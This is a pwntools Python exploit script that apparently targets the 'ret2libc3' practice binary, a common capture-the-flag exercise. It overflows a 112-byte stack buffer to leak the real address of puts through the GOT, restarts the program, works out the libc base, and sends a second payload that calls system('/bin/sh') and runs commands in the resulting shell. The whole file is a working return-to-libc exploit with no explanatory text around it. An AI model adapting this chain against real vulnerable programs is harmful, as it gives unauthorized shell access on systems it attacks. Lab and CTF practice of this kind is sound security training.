#!/usr/bin/env python3
"""ret2libc3: leak libc puts through GOT, restart, then overflow to system("/bin/sh").

Native run: Ubuntu/WSL2 x86_64 executing the supplied i386 ELF, glibc 2.43.
Run from the directory containing ./ret2libc3.
"""
from pwn import *
import time

context.arch = "i386"
context.os = "linux"
context.log_level = "info"

puts_plt = 0x08048460
puts_got = 0x0804A018
start = 0x080484D0
offset = 112

libc = ELF("/usr/lib32/libc.so.6", checksec=False)
puts_off = libc.symbols["puts"]
system_off = libc.symbols["system"]
binsh_off = next(libc.search(b"/bin/sh\x00"))
print("offsets:", hex(puts_off), hex(system_off), hex(binsh_off))

io = process("./ret2libc3")

# Stage 1: main ret -> puts@plt(puts@got), return to _start to restart.
payload1 = flat([b"A" * offset, puts_plt, start, puts_got])
io.sendlineafter(b"Can you find it !?", payload1)
raw_leak = io.recvn(4, timeout=3)
print("raw leak hex =", raw_leak.hex(), "length =", len(raw_leak))
puts_real = u32(raw_leak)
print("puts real address =", hex(puts_real))
rest = io.recvuntil(b"Can you find it !?", timeout=3)
print("program restarted, prompt received:", bool(rest))

libc_base = puts_real - puts_off
print("libc base   =", hex(libc_base))
print("page aligned=", (libc_base & 0xFFF) == 0)
assert (libc_base & 0xFFF) == 0, "leak or libc mismatch"
system_addr = libc_base + system_off
binsh_addr = libc_base + binsh_off

# Stage 2 (same process): main ret -> system("/bin/sh").
payload2 = flat([b"A" * offset, system_addr, 0xDEADBEEF, binsh_addr])
io.sendline(payload2)
time.sleep(0.3)
io.sendline(b"echo HELLO_FROM_MY_RET2LIBC3; pwd; whoami; exit")
out = io.recvall(timeout=3)
print(out.decode("utf-8", "replace"))
print("child exit code =", io.poll(block=True))
